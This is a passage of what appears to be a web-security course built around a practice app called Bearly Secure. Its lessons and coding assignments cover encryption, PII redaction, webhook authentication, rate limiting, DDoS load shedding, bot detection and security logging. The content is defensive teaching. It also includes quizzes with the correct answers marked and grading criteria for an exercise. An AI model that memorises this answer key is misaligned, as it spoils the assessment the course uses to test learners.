Implement encryptDocument with the shared keyring. Return its serialized payload and mark the result as encrypted so storage uses an .enc filename and owner-only permissions.

Implement decryptDocument with the shared keyring so authorized downloads return the original document bytes and reject invalid encrypted payloads.

Move data/uploads/mystery-shack-tax-exemption.pdf to data/fixtures.

Remove the PDF's exceptions from .gitignore and .dockerignore.

Update Dockerfile to copy data/fixtures into the container image.

Start the app.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L7 Secure Database Practices
A database is usually the most valuable file (or set of files) an attacker can steal. It has account records, orders, operational metadata, and relationships that become far more revealing when combined.

There are a lot of database technologies out there, and their security controls vary. SQLite, for example, is an embedded database stored in a local file. It has no database server listening on a port and no built-in network users to lock down. It's just a file on disk, so its main access boundary is the operating system.

Protect the Access
Many networked databases like PostgreSQL, MySQL, and MongoDB have their own user accounts and access controls. I don't want to beat this dead horse too much, but follow the principle of least privilege: only give each user or app the access it needs to do its job. If your application only needs to read and write a few tables, don't give it DROP TABLE or CREATE USER privileges. This limits the damage if an attacker steals the application's credentials.

Protect the Connection
If your database runs on a different host, keep it off the public internet and encrypt the connection when the network path isn't fully trusted. A private network limits who can reach the database, but TLS protects the traffic itself.

Protect Data at Rest
Full-disk encryption protects the storage layer when someone steals a locked physical disk or snapshot. Backup encryption protects backup files when they're copied. Keep your decryption keys separate from the data they protect!

Most good cloud database providers offer these security features out of the box. Make sure they're enabled and that your provider offers them.

#### Quiz

##### Question 1

Bearly Secure uses SQLite and needs to prevent other local OS accounts from reading its live database. Which control fits that boundary?

1. Restrict the database file to the application OS account. (Correct)
2. Increase SQLite's busy timeout.
3. Enable foreign-key enforcement.
4. Create a read-only SQLite network user.

##### Question 2

An attacker copies Bearly Secure's powered-off production volume and off-site backups. Which control most directly protects the stored data?

1. Run database integrity checks every night.
2. Require TLS when the application opens SQLite.
3. Encrypt the volume and backups with separately managed keys. (Correct)
4. Enable write-ahead logging before each backup.

##### Question 3

Bearly Secure is considering moving from SQLite to PostgreSQL on another host. Which additional controls fit that deployment?

1. Use an admin account over the public internet with TLS.
2. Use a least-privilege database account, private network, and TLS. (Correct)
3. Let application authorization replace database access controls.
4. Disable database authentication on a private network.

#### Explained
Here is a breakdown of why each selected answer is correct based on how different databases handle security boundaries:

Question 1: SQLite and Local OS Accounts
Answer: Restrict the database file to the application OS account.

Why it fits: Unlike PostgreSQL or MySQL, SQLite is an embedded database engine. It does not run as a background service listening on a network port, nor does it have its own built-in user authentication system.

The security boundary: A SQLite database is simply a normal file on the disk. Because of this, access control depends entirely on the operating system's filesystem permissions. Setting file ownership and permissions so only the OS user running the application can read or write that file prevents other users or local processes from snooping on it.

Question 2: Powered-Off Production Volumes and Backups
Answer: Encrypt the volume and backups with separately managed keys.

Why it fits: When an attacker gets physical access or copies an offline disk image/snapshot, standard OS login prompts and running service permissions are bypassed because the system isn't running to enforce them.

Data at rest: Full-disk/volume encryption ensures that the raw bytes stored on the drive cannot be read without the decryption key. Encrypting backups protects them when they are copied across networks or stored off-site.

Key management: Decryption keys should always be managed separately from the data itself. If an attacker steals both the encrypted backup and the key stored right beside it, the encryption provides no real protection.

Question 3: Moving to PostgreSQL on Another Host
Answer: Use a least-privilege database account, private network, and TLS.

When moving from a local embedded database to a networked database on a remote host, your attack surface expands to include network traffic and database-level authentication:

Private Network: Keeping the database host off the public internet prevents arbitrary attackers from scanning or attempting brute-force attacks against the port.

TLS (Transport Layer Security): Even on a private network, traffic might pass through shared infrastructure. TLS encrypts the connection between the application and the database in transit, preventing eavesdropping and tampering.

Least-Privilege Database Account: Networked databases have their own user authorization systems. Granting the application only the exact privileges it needs (e.g., SELECT, INSERT on specific tables—never DROP TABLE or superuser privileges) ensures that if the application credentials are ever compromised, the attacker cannot take over the entire database server.

### L8: Personally Identifiable Information
Personally identifiable information (PII) identifies or can be linked to a real person. Names, email addresses, street addresses, and uploaded document names can all qualify.

The thing about PII is that it's useful to attackers even outside your application. It can fuel phishing, identity theft, stalking, account recovery attacks, and social engineering. Unlike a password or API key, a person can't exactly rotate their home address or SSN after a breach.

Protect the Stored Value
Bearly Secure needs shipping details to fulfill an order and show authorized support staff the delivery information. That makes deletion or one-way hashing impractical, but it doesn't justify leaving the data in plaintext.

Serialize the structured shipping details, encrypt them with the shared keyring, and store only the versioned ciphertext. Decrypt them only at an authorized use point. Keep unrelated operational notes free of copied PII.

Prefer Stable IDs
Identifiers like userId, orderId, and uploadedFileId usually provide enough context to investigate an event without copying the customer's email, shipping address, or filename into your logs.

For example, this event keeps its diagnostic value:

{
  "event": "checkout_completed",
  "userId": 42,
  "orderId": 108,
  "totalCents": 2499,
  "shippingAddress": "[REDACTED]"
}

An authorized employee can use the IDs to retrieve the relevant record through a controlled system, but an attacker who steals just the log doesn't get the customer's identity or address.

These IDs are pseudonymous, not truly anonymous. Anyone with access to the application database can probably still connect them back to a person.

Assignment
Bearly Secure already routes shipping details through intentionally insecure storage transforms and keeps them out of operational notes. Encrypt those shipping details and extend the centralized log redaction policy.

In internal/orders/shipping.go, implement EncryptShippingDetails by serializing the complete structure and encrypting it with the shared keyring.

Implement DecryptShippingDetails by decrypting and parsing the payload. Reject malformed structures or missing fields.

In internal/logging/logger.go, centrally redact the following fields while preserving stable IDs and useful non-sensitive metadata:

"email"

"shippingName"

"shippingAddress"

"shippingCity"

"shippingRegion"

"shippingPostalCode"

"originalName"

Start the app.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L9: Financial Data
Financial data creates a direct path from disclosure to fraud. A leaked email address is bad, of course. But a leaked credit card number or bank account number is usually much, much worse.

The best solution is often to not handle card data at all. A payment provider can host the payment page, collect the card details, and tell your application whether the payment succeeded:

The application creates a pending order with the server-calculated amount and redirects the customer to the provider.

The provider collects and processes the card details on its own site.

The provider sends the result to an authenticated webhook in the application.

If you're a developer at a payment provider, you have no choice but to handle card data. But many companies can and should avoid that responsibility.

Authenticate the Result
A webhook is a server-to-server request, so you can't rely on browser Origin or Referer headers, and CSRF middleware shouldn't sit in front of it. Instead, the receiver authenticates the request by verifying a shared secret or signature from the provider before changing an order.

The payload also needs a stable identifier for the exact operation being updated. For example, match a numeric orderId in the provider's payload to an internal order ID – not to a customer email or other mutable customer data.

This boundary lets the application retain the order ID, along with the amount and the payment status, without receiving card numbers or verification codes.

Assignment
Bearly Secure already creates pending orders, redirects customers to PawPal, and has a webhook route. But it trusts every claimed approval! Authenticate and validate PawPal's result before the existing route marks an order as paid.

In internal/integrations/pawpal/pawpal.go, update VerifyWebhook to accept three parameters – the provided key, the expected key, and the JSON payload – and implement authentication and validation:

Compare equal-length keys with subtle.ConstantTimeCompare. If they don't match, return a WebhookUnauthorized outcome.

Confirm the payload is a JSON object whose orderId is a positive safe integer (a whole number up to 9_007_199_254_740_991) and whose status field is "approved". Otherwise, return a WebhookMalformed outcome.

If both checks pass, return a WebhookApproved outcome with the orderId.

In internal/integrations/pawpal/handler.go, pass the X-PawPal-Key request header, the handler's expected PawPal API key, and the decoded request payload to VerifyWebhook.

Start the app.

Bearly Secure registers POST /integrations/pawpal/webhook on mainMux rather than dynamicMux so browser origin validation doesn't block server-to-server webhook requests. If webhook calls unexpectedly return 403 Forbidden, check internal/httpserver/app.go to make sure your origin-validation middleware wraps dynamicMux only.

With Bearly Secure still running, run and submit the CLI tests from the project root.

## CH11: DDoS
### L1: DoS
A Denial-of-Service (DoS) attack isn't like most "hacks"... it has nothing to do with "breaking in." It's about overwhelming a system so its regular users can't use it.

Attackers use DoS for extortion, sabotage, or distraction while they exploit another vulnerability.

A "regular" DoS attack comes from a single source. It's a flood of requests – sometimes hundreds, thousands, or even millions per second – that can overwhelm your server's ability to respond to anything else.

I've DoS'd myself by accident by running a local script against my own API that does some expensive operation (like aggregating user metrics) in a tight loop without any rate limiting. Oops.

A single-source DoS is much easier to handle than a distributed attack, but blocking one IP address isn't always enough. Shared networks can put many legitimate users behind one address, and a single expensive request can do plenty of damage on its own.

Assignment
Bearly Secure has no application-wide traffic ceiling. fixedWindowLimiter already handles fixed-window counters, client keys, headers, and limit responses. Finish fixedWindowRateLimiter in internal/httpserver/middleware.go, then apply it globally.

Call newFixedWindowLimiter once with the options passed to fixedWindowRateLimiter.

Return middleware that calls the limiter's consume method with the request.

When the limiter reports that the request is limited, call its reject method and return without calling the next handler.

Otherwise, call setRateLimitHeaders and the next handler.

In internal/httpserver/app.go, apply a global limit of 100 requests per client IP per minute to dynamic traffic.

Use the configured trusted-proxy hop count when selecting the client IP.

Keep /health outside the limit so infrastructure can still check the app.

Start the app.

The in-memory store is deliberate for this local exercise. A multi-instance production deployment needs a shared limiter at the edge or a shared store so every instance sees the same counters.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L2: Rate Limiting
Rate limiting sets a maximum number of requests within a time window. For example, you might allow each customer to generate five reports per minute.

Once the limit is hit, reject new requests with 429 Too Many Requests and a Retry-After header. If you've ever used an AI provider, you've probably seen these... a lot.

Failing intentionally with an error message is much better than letting the server actually run out of resources and crash.

Choosing a Limiter Key
Rate limits are applied based on who is making the request:

User ID – usually the best option for authenticated endpoints

API key – great for machine-to-machine APIs

IP address – useful before authentication, but shared networks can cause false positives

Rate limiting is most effective at the CDN, load balancer, or in middleware that runs before your expensive application logic. The earlier you block abuse, the less it costs you.

Assignment
The public product API is cheap to call repeatedly and useful to scrapers. Add a stricter endpoint-specific limit without changing its normal responses or public CORS policy.

In internal/httpserver/app.go, create another fixedWindowRateLimiter allowing 30 requests per client IP per minute.

Use the trusted-proxy-aware client IP key and return a JSON 429 Too Many Requests response when limited.

Apply the limiter only to GET /api/products. Keep Access-Control-Allow-Origin: * on successful and rate-limited responses.

Start the app.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L3: Protecting Auth from Abuse
Login and password-reset routes are unauthenticated and expensive, making them natural brute-force and credential-stuffing targets.

Be sure to apply the rate limit before any expensive database work or password verification, so abusive traffic doesn't cause unnecessary load on your servers!

Use both a source limit, like the request's IP, and an account limit, like the username or email being attacked. A source limit slows one caller attacking many accounts, and an account limit protects one account from attackers rotating through different IP addresses.

Don't apply account limits only to known usernames or emails. Different behavior can expose which accounts exist, so rate limit both known and unknown accounts the same way.

Assignment
Protect login and password-reset requests with both source- and account-based limits.

In internal/httpserver/app.go, create trusted-proxy-aware source limiters for:

POST /login and POST /login/totp: 20 attempts per IP every 15 minutes

POST /password-reset: 10 attempts per IP per hour

Create account limiters keyed by the trimmed, lowercased submitted email from request.PostForm for:

POST /login: 5 attempts per account every 15 minutes

POST /password-reset: 3 attempts per account per hour

Compose the middleware so the existing parseForm runs before the account limiter (leaving request.PostForm populated without calling request.ParseForm() again). Apply the source limiter before the account limiter, and run both before password verification or other expensive work.

Return the same 429 Too Many Requests error page and retry metadata for limited known and unknown accounts.

Start the app.

The local counters remain in memory. Production limits need a trusted proxy configuration and a shared store or edge service.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L4: Throttling Requests
Throttling and rate limiting are often used interchangeably... but when we get super picky about definitions, they're a bit different.

Rate limiting is a per-client allowance

Throttling is a shared processing ceiling for an expensive operation

Throttling is useful when expensive work or a fragile downstream system can saturate under traffic spikes. For example, on Boot.dev we generate preview images for profile pages, but if 1000 users all request a new image at the same time, our image service throttles the requests to avoid becoming overwhelmed.

Shared Throttle
Imagine a report generation service that's only allowed to start five jobs per second across all clients. Rotating IP addresses doesn't help an attacker because everyone shares the same ceiling.

Rejected requests should get 429 Too Many Requests with a Retry-After header so clients know when to try again.

Assignment
Product search is Bearly Secure's expensive public query surface.

Add a shared throttle to GET /search.

fixedWindowRateLimiter already tracks requests and adds the standard rate-limit and Retry-After headers. Implement the provided SearchThrottle middleware, then wrap the search route's existing handler.

In internal/httpserver/middleware.go, implement SearchThrottle:

5 requests per second.

Use a constant key so every caller shares one counter. Rotating client IPs must not bypass the ceiling.

When the throttle rejects a request, return a 429 Too Many Requests error page with the heading Search Is Busy and message Try again shortly.

In internal/httpserver/app.go, wrap the existing GET /search handler with SearchThrottle.

Start the app.

This in-memory throttle creates one shared ceiling per Bearly Secure process. A multi-instance production deployment needs a shared limiter at the edge or in a shared store.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L5: Queuing Work
A throttle limits how quickly work begins by delaying or rejecting excess requests. A queue accepts work now and holds onto it for later processing.

Throttling is the right answer when the client needs an immediate response, but queuing is usually the better choice when the work can be done asynchronously.

For example, a Google search probably needs an immediate response, so excess requests should get a 429. A PDF report export, on the other hand, can be queued. When it's ready, the system can email the user a download link.

With queuing, throughput matters more than latency. It's "how many PDFs can I generate per hour," not "how many minutes does an individual PDF take to generate."

The simplest queuing system is a database table that tracks work to be done, plus a background worker that processes it. More sophisticated options like RabbitMQ or Redis Streams exist as well.

#### Quiz
##### Question 1

After Bearly Secure records a paid order, its confirmation email doesn't need to be immediate. Which approach fits that work?

1. Throttle emails by the customer's IP address.
2. Reject the payment when the email worker is busy.
3. Queue the email for a background worker. (Correct)
4. Keep the webhook open until the email sends.

##### Question 2

A report worker takes four minutes per PDF, but customers only need the reports eventually. Which metric matters most?

1. Time for the fastest report.
2. Time each browser connection stays open.
3. Requests allowed per customer IP.
4. Reports completed per hour. (Correct)


##### Question 3

Which is the simplest queue design for a small Bearly Secure deployment?

1. A per-IP rate limiter.
2. A longer HTTP request timeout.
3. A jobs table and a background worker. (Correct)
4. A browser local-storage list.

#### Explain

Let's break down each of the questions and why those answers fit the concepts of queuing and asynchronous work:

Question 1: After Bearly Secure records a paid order, its confirmation email doesn't need to be immediate. Which approach fits that work?
Answer: Queue the email for a background worker.

Why:

Sending an email involves contacting a third-party email provider or an SMTP server, which can be slow, fail intermittently, or introduce network latency.

The customer needs to know their payment succeeded right away, but the actual email can arrive a few seconds or minutes later.

If you kept the connection open until the email sent, any delay in the email service would freeze or time out the user's checkout experience.

By putting the email task into a queue, the main web server records the order, quickly responds to the user, and lets a separate background worker handle sending the email asynchronously.

Question 2: A report worker takes four minutes per PDF, but customers only need the reports eventually. Which metric matters most?
Answer: Reports completed per hour.

Why:

When work is queued and processed asynchronously, users are not actively waiting on an open HTTP connection for the result.

Since latency (how fast an individual job finishes from start to end) is less critical for eventual tasks, the system's primary concern is throughput: ensuring jobs don't pile up faster than they can be cleared.

"Reports completed per hour" measures total throughput—how much total work your worker pool can chew through over time.

Question 3: Which is the simplest queue design for a small Bearly Secure deployment?
Answer: A jobs table and a background worker.

Why:

While dedicated message brokers like RabbitMQ or Redis Streams are powerful, they add operational complexity (new services to deploy, configure, monitor, and maintain).

Almost every web application already has a database. Adding a jobs table (with columns like status, payload, and created_at) and having a small worker process query it for pending rows is the lowest-overhead way to introduce a queue without introducing new infrastructure.

### L6: Resource Limits
Rate limiting controls how often a client can call your API. Resource limits control how much work a single request can demand. For example:

Request body size – limit the size of incoming JSON or file uploads

Processing time – set a maximum time for database queries or third-party API calls

Result size – cap the number of items returned in a list or the size of a generated report

I used to do a lot of work with the Facebook and Instagram APIs, and their limits were based on request processing time. One complex query can be 100x more expensive than ten simple ones!

Body and Upload Limits
HTTP servers should enforce a maximum request body size. Go's http.MaxBytesReader stops a handler from reading beyond an explicit limit:

request.Body = http.MaxBytesReader(responseWriter, request.Body, 32*1024)

File uploads need their own limits. A multipart request includes file bytes and encoding overhead, so limit both the request body and the bytes read from each uploaded file. Also reject extra files instead of quietly processing the first one.

Go's io.LimitReader is useful for enforcing the per-file boundary after parsing the multipart form.

Keep in mind that a tiny compressed file can still expand into gigabytes, and a small input to an evil regex can burn through your server's CPU. Limit the resource that can actually be exhausted.

Assignment
Bearly Secure has the limit settings and max-aware APIs, but several request paths don't enforce them yet.

Complete the app's per-request resource limits.

In internal/httpserver/auth.go, update the shared parseForm middleware to cap each parsed form body at maxBodyBytes. Preserve the existing 413 Content Too Large response for oversized forms.

In internal/httpserver/app.go, pass options.MaxUploadBytes to both tax-document upload handlers:

Individual documents handled by uploads.Handler.

ZIP archives handled by support.Handler.

In internal/uploads/handler.go and internal/support/handler.go, require exactly one file per upload.

In internal/httpserver/app.go, pass options.MaxPublicProductResults to both the storefront and API handlers so /, /search, and /api/products return at most 50 products.

Start the app.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L7: Timeouts
Requests that take too long hold connections open and consume server resources, making DoS attacks much more effective. Go's http.Server exposes separate timeouts for each phase of a connection:

server := &http.Server{
    Addr:              ":3030",
    Handler:           handler,
    ReadHeaderTimeout: 10 * time.Second,
    ReadTimeout:       30 * time.Second,
    WriteTimeout:      30 * time.Second,
    IdleTimeout:       120 * time.Second,
}

ReadHeaderTimeout and ReadTimeout stop slow clients from tying up a connection while sending a request. WriteTimeout bounds response writes, and IdleTimeout closes keep-alive connections that sit unused.

Server timeouts don't cancel a slow operation inside a handler. For that, derive a deadline from the request's context.Context and pass it into the work:

timeoutContext, cancel := context.WithTimeout(request.Context(), 2 * time.Second)
defer cancel()

reservation, err := reserve(timeoutContext, order)

If reserve is still running after two seconds, the deadline expires, timeoutContext.Done() closes, and timeoutContext.Err() returns context.DeadlineExceeded. Creating a deadline can't stop code that ignores it. The operation must receive from the context's Done channel and return the error.

These timeouts are useful for database queries, third-party API calls, and anything else that can hang indefinitely.

Assignment
Bearly Secure's simulated Acorn fulfillment reservation can stall checkout indefinitely.

Bound both incoming requests and the fulfillment call.

In the httpserver.NewServer constructor in internal/httpserver/server.go, configure the Bearly Secure http.Server with finite timeouts:

10 seconds to read request headers.

30 seconds to read a request.

30 seconds to write a response.

120 seconds for an idle keep-alive connection.

In internal/checkout/handler.go, call the provided acorn.ReserveWithTimeout function instead of acorn.Reserve.

When fulfillment returns context.DeadlineExceeded, stop checkout and return 503 Service Unavailable with:

Retry-After: 1

The existing checkout error page with Shipping is temporarily unavailable. Try again shortly.

Keep handling every other fulfillment error with the existing internal-error response.

Start the app.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L8: Usage Quotas
Rate limits cap short-window activity, like "10 requests per minute," while quotas cap sustained usage, like "1,000 exports per month." The first protects your server from being overwhelmed right now; the second limits cost and abuse over time.

Modern web apps often trigger expensive work behind the scenes: sending emails, generating PDFs, calling third-party APIs, running AI inference, or processing payments. Quotas simply put a ceiling on that cost.

Good candidates include email sends, SMS messages, AI completions, image generation, and report exports. They're either expensive per unit or abusable at volume... but usually both.

Checking the quota and incrementing usage must be atomic. If you read first and write later, concurrent requests can all spend the same last remaining unit.

Assignment
The warehouse integration can use its API key without a long-term ceiling.

Enforce the prebuilt daily quota.

In internal/api/handler.go, update WarehouseOrders to call the provided ConsumeQuota method only after the API key and its orders:read scope are validated.

Handle quota results with the provided SetQuotaHeaders and RespondWithQuotaExhausted helpers:

Set the limit, remaining, and UTC-day reset headers.

Return the quota-exhausted response and stop when the request isn't allowed.

Include the result of ToQuotaResponse under quota in each successful warehouse response.

Handle quota-consumption errors with the route's existing internal-error response.

Start the app.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L9: DDoS
A Distributed Denial-of-Service (DDoS) attack is much harder to deal with than a regular DoS, because traffic comes from many different sources, often thousands or millions of IP addresses. You can't just block them all, and even if you could, new ones pop up immediately. Typical signals of a DDoS are:

Sudden traffic from unrelated IPs – no geographic or referral pattern consistent with a real event

Repeated hits to the same expensive endpoint – report generation, search, or export endpoints called at high frequency

Low session completion – high request rate but almost no follow-through actions

Requests that skip normal user flow – hitting authenticated endpoints without a prior login sequence

Many DDoS attacks use botnets, which are networks of compromised devices controlled remotely. Others use reflection and amplification to make public servers flood the victim.

Once an attack saturates your origin's network connection, application code can't help: legitimate traffic can't reach it either. The flood needs to be filtered before it consumes your bandwidth.

Assignment
Per-client limits are not enough when a distributed flood consumes all available request capacity.

Add global in-flight request load shedding.

In internal/httpserver/middleware.go, implement the provided LoadShedder middleware:

Panic on non-positive concurrency caps or retry delays when LoadShedder is called, before allocating the channel.

Use a shared buffered channel to track in-flight requests without blocking excess work.

Set X-In-Flight-Limit to the configured cap on every response that passes through the middleware.

When the channel is full, use httpx.RespondWithJSON to return 503 with a Retry-After header and the JSON error Service is at capacity.

After accepting a request, defer releasing its capacity before calling the next handler, so panics release it too.

In internal/httpserver/app.go, apply the load shedder to dynamic traffic before the global rate limiter. Configure a 50 request cap and a 1 second retry delay, and keep /health outside it.

Start the app.

This is graceful degradation, not complete DDoS protection. A large volumetric attack must be filtered before it reaches the application.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L10: Mitigating DDoS
Effective DDoS defense is layered. Each layer absorbs or drops traffic before it reaches the next:

CDN – serves cached responses and can absorb traffic before it reaches your servers

WAF (Web Application Firewall) – blocks known bad patterns, malformed requests, and flagged IPs

Load balancer – spreads accepted traffic across healthy application instances and removes unhealthy instances from rotation

Rate limiting – slows abusive clients, applied per IP, API key, or user

Application – bounds request work, uses timeouts, and sheds load when capacity is exhausted

Database – limits connections and expensive queries so the application cannot overwhelm its own storage layer

Autoscaling – buys time under unexpected load, but doesn't solve abuse on its own

Click to hide video

Because DDoS is a problem of scale and volume, most production systems sit behind a service like Cloudflare, AWS Shield, Azure DDoS Protection, or Google Cloud Armor. They can filter traffic before it consumes your origin's bandwidth.

Even with edge protection, your app still needs rate limits, resource limits, timeouts, and load shedding for traffic that gets through. And sometimes a traffic spike is legitimate – and a good thing!

`Oh no, ten thousand people are trying to send me Stripe payments at the same time... /s`

#### Interview with Boots
Boots
A distributed flood against Bearly Secure's product search is saturating the origin's network connection. The app already rate-limits requests, but legitimate traffic cannot reach it.

What should the team do, and why aren't application rate limits enough?

#### Solution
That's exactly it. Across your answers, you've covered each part of the problem:

What to do: Use a CDN or DDoS protection service to filter traffic upstream, before it reaches the origin's network connection.

Why rate limits aren't enough: The app's rate limiter only runs after a request has already crossed the origin's network connection, so it can't stop a flood from saturating that connection in the first place.

Defense in depth: Keep the application rate limits even with edge protection, because some traffic will still reach the origin, and those limits help keep it from overwhelming the app's resources.

You correctly identified that the bottleneck is the network link itself, so the defense has to start before traffic reaches it, while the application layer continues to protect against whatever gets through.


Boots is expecting you to satisfy the acceptance criteria:

- The student should engage an edge or DDoS protection provider to absorb and filter the flood before it consumes origin bandwidth.
- They should explain that application rate limits run only after traffic reaches the already saturated origin.
- They should retain application limits and load shedding for traffic that the edge allows through.

### L11: Bot Detection
Bot detection can reduce automated abuse of application features, but it neither stops every unwanted bot nor absorbs a DDoS flood. These checks only run after traffic reaches your application, and legitimate crawlers, monitors, and API clients can look automated too.

Risk Signals
Good detection combines multiple weak signals. Any single signal is noisy – a high request rate could be a bot or a legitimate power user. Multiple signals together are more useful:

Rate pattern – requests per minute from the same source, burstiness, and timing regularity

IP and ASN reputation – known bad actors, cloud provider exit nodes, and residential proxy ranges

User agent and header consistency – automated clients often send incomplete or inconsistent headers

Behavioral patterns – session completion rate, navigation sequence, timing between actions


Four weak signals, a rate pattern of requests per minute, IP and ASN reputation, user agent and header consistency, and behavior timing and burstiness, all feed a risk scorer that combines them. It then routes each request to allow (low risk, proceed), challenge (re-auth or CAPTCHA), or block (high risk, reject).

A suspicious IP alone isn't enough to block a request, but a suspicious IP combined with an unusual user agent and a high request rate is much more interesting.

Most companies I've worked for used an off-the-shelf cloud product for bot detection at scale instead of rolling their own.

Assignment
Bearly Secure's sign-up form accepts every request that reaches it.

Connect the bot-risk policy to sign-up.

Add this hidden companyWebsite honeypot field to the sign-up form in web/templates/auth.html:

<label hidden>
  Leave this field blank
  <input
    name="companyWebsite"
    type="text"
    tabindex="-1"
    autocomplete="off"
  />
</label>

In the POST /signup handler in internal/httpserver/auth.go, call the provided botdetection.ProtectSignup function before creating an account. Stop handling the request when the function reports that it challenged or blocked the signup.

Start the app.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L12: CAPTCHA
A CAPTCHA is an anti-automation challenge for requests that are suspicious but not risky enough to block outright.

A CAPTCHA can reduce automated abuse of a form, but it does not absorb a DoS flood. The request still reaches your infrastructure before the challenge is evaluated.

You've certainly seen CAPTCHAs before:

Three CAPTCHA examples: a Cloudflare page saying example.net needs to review the security of your connection before proceeding, a reCAPTCHA 'I'm not a robot' checkbox, and a reCAPTCHA image grid asking to select all images with traffic lights before clicking Verify.

CAPTCHA Data Flow
Here's how the challenge -> token -> verification flow works:


CAPTCHA flow in three lanes, Browser, Application Server and CAPTCHA provider: in the browser, 1 Do challenge sends the challenge to the provider's 2 Validate challenge and issue token, which returns a token to the browser's 3 Submit token and form; that leads to the server's 4 Request token verification, which goes to the provider's 5 Verify token, which returns to the server's 6 Process form response; it ends in the browser at 7a Success when valid or 7b Reject/Error when invalid.

Server-side verification is mandatory (though a CDN or reverse proxy may handle it for you). If you skip this step, the CAPTCHA provides no protection at all – an attacker just omits the token and sends the request directly.

#### Quiz
1. Who is CAPTCHA designed to block? — Bots
A CAPTCHA is an anti-automation challenge. Its purpose is to distinguish between human users and automated scripts (bots) so that bots cannot abuse forms, spam endpoints, or automate actions meant for people.

2. Which requests should require CAPTCHA verification? — Any requests that might be a bot
CAPTCHAs are meant for requests that look suspicious—meaning they might be automated, but aren't risky enough to block outright.
- If you know for sure a request is a bot, you can just block it immediately without wasting time on a challenge.
- If you require it for all requests, you create unnecessary friction for clearly legitimate users.

3. CAPTCHA is verified by the client. — FALSE
While the user solves the challenge in the browser (the client) and receives a token, the actual verification of that token must happen on the server (or via a CDN/reverse proxy). If you relied on the client to verify itself, an attacker could simply bypass the browser, omit or fake the token, and send requests directly to your server.

## CH12: Incident Response
### L1: Observability
If you're learning about an attack from your own users (or worse, TechCrunch), you've done something horribly wrong.

Many attacks start with indicators: more failures than normal, odd timings, repeated requests that don't quite look human. Good logs and metrics are how you notice those patterns before too much damage is done.

Logs and Metrics
Logs answer what exactly happened – which user, which IP, which endpoint, what outcome. They're queryable records you can search during an investigation.

Metrics answer how often something is happening and whether it's normal. They're aggregated counts and rates that you can graph and alert on.

A useful security log entry includes enough context to reconstruct what happened without exposing sensitive data. It should include things like:

timestamp

endpoint or action

outcome

user ID (not email)

source IP

request ID

It should exclude or redact:

passwords

tokens

full request bodies

any other PII you don't need for the investigation

Good logs and metrics aren't just about uptime and performance. They're a preventive security feature!

Suspicious Patterns
A single failed login is no big deal, but 3,821 failed logins from the same IP in a single minute are likely a sign of a brute-force attack:
```
2024-05-10T09:12:01Z login_attempt outcome=failure userId=null ip=203.0.113.10
2024-05-10T09:12:03Z login_attempt outcome=failure userId=null ip=203.0.113.10
2024-05-10T09:12:05Z login_attempt outcome=failure userId=null ip=203.0.113.10
2024-05-10T09:12:07Z login_attempt outcome=failure userId=null ip=203.0.113.10
```
Assignment
Bearly Secure's authentication logs cannot reliably connect an event to the request that caused it. The handlers already use a logAuthenticationEvent wrapper in internal/httpserver/auth.go, but it's a pass-through that adds nothing to the log entry.

Add correlated structured logging to the login and password reset flows.

Add middleware that assigns every request a server-generated UUID with uuid.NewV4() from Go's standard uuid package and returns it in the X-Request-ID response header using .String(). Carry the ID as a uuid.UUID in the request's context.Context. Ignore any client-supplied request ID.

Give authHandler a trustedProxyHops field, set from options.TrustedProxyHops in app.go.

Update logAuthenticationEvent so that, in addition to the fields it's given, every event records:

requestId: the ID from the request's context, converted to a string with .String()

sourceIp: use clientIPKeyWithTrustedProxies with the handler's new hop count

userId: the user ID from the event fields, or nil when no ID was provided so the key is always present

outcome: "success" or "failure", based on the event's success field

Start the app.

With Bearly Secure still running, run and submit the CLI tests from the project root.

### L2: Alerts
Alerts tell you when a monitored condition needs attention. They can come from metrics, logs, or other events. For example, you might want a Slack bot to ping your on-call engineer(s) when:

Your login failure rate exceeds 5% for more than 5 minutes

Your password reset endpoint is called 10 times in a single minute

Your "export all contacts" handler receives more than 3 invalid-password attempts in 30 minutes

When an alert fires, the on-call engineer needs to actually know what to do. They should have documentation or tools that help them:

Meaning – one sentence explaining the condition

First steps – check this dashboard, run this query, look at this log

Common causes – deployment just went out, database connection pool exhausted, third-party API down

Escalation – who to contact if the first responder can't resolve it

Keep documentation short, or even better, build it directly into your systems. If someone has to read three pages at 3 AM, it won't get read.

Assignment
Individual authentication events are useful during an investigation, but nobody should have to spot an active attack by tailing a log.

Emit structured security alerts when authentication activity crosses a threshold.

Check the first parameter of AuthAlertThreshold.Record in internal/observability/auth_alerts.go. Older starter code expects a string; newer code expects a uuid.UUID. Pass the request ID directly when its type matches. If your request-ID helper returns a uuid.UUID but Record expects a string, pass requestID(request.Context()).String(). You don't need to change the tracker itself.

Add two provided observability.AuthAlertThreshold trackers to the authentication handler:

Failed logins:

Set signal to "failed_logins".

Set a threshold of three attempts per source IP in five minutes.

Password-reset requests:

Set signal to "password_reset_requests".

Set a threshold of three requests per source IP in ten minutes.

Record failed password and TOTP logins, but don't count successful logins.

Record every password_reset_request event, whether or not the email belongs to an account.

Pass each tracker the request ID, trusted source IP, and known user ID or nil so its structured alert contains the correlated context.

Start the app.

These local counters model an alerting signal. A production deployment would aggregate events across application instances and route alerts through its monitoring system.

With Bearly Secure still running, run the CLI tests from the project root. Restart the app between each run or submit.

### L3: Responsible Disclosure
Sometimes the person who finds a vulnerability in your system is not an attacker. It might be a security researcher, an employee, or just someone who wants to make a responsible disclosure.

How you handle that report will determine whether you fix the issue quietly or your boss hears about it through an X post.

Publish a Security Policy
If someone finds a bug in your application, they need an easy way to tell you. RFC 9116 standardizes a security.txt file served at /.well-known/security.txt, something like:

Contact: mailto:security@example.com
Policy: https://example.com/security-policy
Expires: 2027-02-06T00:00:00.000Z

Contact and Expires are required. Policy is optional, but useful when you publish disclosure guidance. The Expires field marks when the document becomes stale, and RFC 9116 recommends setting it less than a year in the future. Update it before then! Without security.txt, researchers are left digging around your (probably terrible) marketing website for a contact form.

When a report arrives, acknowledge it! A reporter who gets nothing but silence may decide that public disclosure is the only way to get the issue fixed.

Bug Bounties
